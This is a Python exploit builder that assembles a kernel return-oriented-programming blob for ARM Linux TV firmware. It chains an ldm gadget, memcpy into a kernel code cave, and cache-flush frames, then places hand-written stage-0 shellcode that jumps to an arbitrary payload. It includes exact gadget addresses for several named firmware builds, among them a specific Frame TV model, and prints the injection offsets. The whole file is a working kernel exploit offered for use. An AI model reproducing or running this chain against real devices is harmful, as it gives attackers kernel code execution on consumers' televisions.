#!/usr/bin/env python3
"""Build the calibration-free cave-copy control blob.

The first 40 bytes are consumed by the kernel gadget
  ldm ip,{r2,r3,r4,r7,r8,r9,sl,sp,lr,pc}
while memcpy copies the same source to CAVE-40. Consequently source+40 is the
copy-window exit frame at CAVE, source+80 the runtime-r1 saver frame,
source+108 the coherent-flushed stage-0, source+132 the flush-wrapper frame,
and source+152 the full payload.

Profiles are exact shipped/lab addresses derived by ROPgadget + ksymtab.
"""
import argparse, struct

PROFILES = {
    "lab": {
        "ldm_ip": 0xC04DD17C,
        "copy_window": 0xC0108024,
        "memcpy": 0xC01FACA0,
        "save_r1": 0xC0451A70,
        "flush_wrapper": 0xC001270C,
        "coherent": 0xC001CFC0,
    },
    "nike": {
        "ldm_ip": 0xC05455BC,
        "copy_window": 0xC010F424,
        "memcpy": 0xC020B120,
        "save_r1": 0xC04B35CC,
        "flush_wrapper": 0xC00128EC,
        "coherent": 0xC001D808,
    },
    "frame": {
        # QE32LS03CBUXXN, T-KSU2ECDEUC-0080 (Linux 5.4.77, build 2024-09-22)
        "ldm_ip": 0xC0733F3C,
        "copy_window": 0xC0378BC8,
        "memcpy": 0xC06EB120,
        "save_r1": 0xC00AB63C,
        "flush_wrapper": 0xC0013938,   # add r1,r4,#0x1000; mov r0,r4; bl coherent; ldm sp,{r4,r5,fp,sp,pc}
        "coherent": 0xC001E288,
        "frame_regs": 10,
        "flush_frame_at_sp": True,
    },
    "frame2002": {
        # same TV, kernel from the 2000.2 firmware (Linux 5.4.77, build 2024-02-14)
        "ldm_ip": 0xC072AA3C,
        "copy_window": 0xC0373340,
        "memcpy": 0xC06E3020,
        "save_r1": 0xC00A689C,
        "flush_wrapper": 0xC0013938,
        "coherent": 0xC001E288,
        "frame_regs": 10,
        "flush_frame_at_sp": True,
    },
    "tv": {
        "ldm_ip": 0xC053107C,
        "copy_window": 0xC010A158,
        "memcpy": 0xC02014C0,
        "save_r1": 0xC04A4E5C,
        "flush_wrapper": 0xC0012B94,
        "coherent": 0xC001CEE8,
    },
}

CAVE = 0xC0008400
DEST = CAVE - 40
STORE_FRAME = CAVE + 40
STAGE0 = CAVE + 68
FLUSH_FRAME = CAVE + 92
FULL = CAVE + 112
FAKE_SP = CAVE + 0xA00
SAVE_IP = CAVE + 0x900

def p32(x): return struct.pack("<I", x & 0xffffffff)
def words(*xs): return b"".join(p32(x) for x in xs)

def build(profile, payload):
    p = PROFILES[profile]
    nregs = p.get("frame_regs", 7)
    at_sp = p.get("flush_frame_at_sp", False)

    if nregs == 10:
        store_frame_addr = CAVE + 40
        stage0_addr = store_frame_addr + 40
        full = stage0_addr + 24
    else:
        store_frame_addr = CAVE + 40
        stage0_addr = CAVE + 68
        full = CAVE + 112

    if at_sp:
        # The 4 KiB wrapper returns through `sp`, so its frame lives at FAKE_SP
        # and the copy must reach that far.
        copy_len = FAKE_SP + 20 - DEST
    else:
        copy_len = full - DEST + len(payload)
    copy_len = (copy_len + 3) & ~3

    # The frame copy_window takes the length from r2 directly; the 4.1.10 one
    # copies it from r4 into r2 first.
    len_in_r2 = p.get("frame_regs", 7) == 10
    ldm = words(
        copy_len if len_in_r2 else 0x41414141,   # r2
        p["memcpy"],       # r3
        copy_len,          # r4 (legacy) / r2 (frame profile)
        0x42424242,        # r7
        0x43434343,        # r8
        0x44444444,        # r9
        0x45454545,        # sl
        FAKE_SP,           # sp
        0x46464646,        # lr
        p["copy_window"],  # pc
    )

    if nregs == 10:
        # 10-register epilogue: fp sits at index 7, sp at 8, pc at 9
        frame1 = words(
            SAVE_IP - 0x18, 0x47474747, 0x48484848, 0x49494949,
            0x4a4a4a4a, 0x4b4b4b4b, 0x4c4c4c4c,
            store_frame_addr + 40,   # fp -> end of the 40-byte store frame
            FAKE_SP,
            p["save_r1"],
        )
        store_frame = words(
            stage0_addr,             # r4: flush range start (stage-0)
            0x4d4d4d4d, 0x4e4e4e4e, 0x4f4f4f4f, 0x50505050, 0x51515151, 0x52525252,
            0x53535353,              # fp (unused)
            FAKE_SP,
            p["flush_wrapper"],
        )
    else:
        frame1 = words(
            SAVE_IP - 0x18, 0x47474747, 0x48484848, 0x49494949,
            0x4a4a4a4a, 0x4b4b4b4b, 0x4c4c4c4c,
            store_frame_addr + 28,
            FAKE_SP,
            p["save_r1"],
        )
        store_frame = words(
            stage0_addr,
            0x4d4d4d4d, 0x4e4e4e4e, 0x4f4f4f4f,
            CAVE + 92 + 20,
            FAKE_SP,
            p["flush_wrapper"],
        )

    full_end = full + len(payload)
    stage0 = words(
        0xE1A00004,        # mov r0,r4
        0xE1A01005,        # mov r1,r5
        0xE59F3004,        # ldr r3,[pc,#4] -> literal at +20
        0xE12FFF33,        # blx r3
        0xE1A0F004,        # mov pc,r4
        p["coherent"],
    )

    flush_frame = words(full, full_end, 0x50505050, FAKE_SP, stage0_addr)

    if at_sp:
        body = ldm + frame1 + store_frame + stage0 + payload
        # the wrapper returns through sp, so the frame must sit exactly at FAKE_SP
        pad = b"\x51" * (FAKE_SP - DEST - len(body))
        if len(pad) < 0:
            raise AssertionError("cave layout overlaps (sp flush frame)")
        out = body + pad + flush_frame
    else:
        pad = b"\x51" * (full - DEST -
                          (len(ldm) + len(frame1) + len(store_frame) + len(stage0) + len(flush_frame)))
        if len(pad) < 0:
            raise AssertionError("cave layout overlaps")
        out = ldm + frame1 + store_frame + stage0 + flush_frame + pad + payload
    out += b"A" * (copy_len - len(out))
    return out


def main():
    ap=argparse.ArgumentParser()
    ap.add_argument("--profile",choices=PROFILES,required=True)
    ap.add_argument("--payload",required=True)
    ap.add_argument("--out",required=True)
    a=ap.parse_args()
    payload=open(a.payload,"rb").read()
    out=build(a.profile,payload)
    open(a.out,"wb").write(out)
    print(f"wrote {a.out}: {len(out)} bytes; inject at payload offset 1420")
    p = PROFILES[a.profile]
    print(f"frame register puts: r6@528={DEST:#x} fp@548={CAVE+40:#x} "
          f"sp@552={FAKE_SP:#x} pc@556={p['ldm_ip']:#x}")

if __name__=="__main__": main()
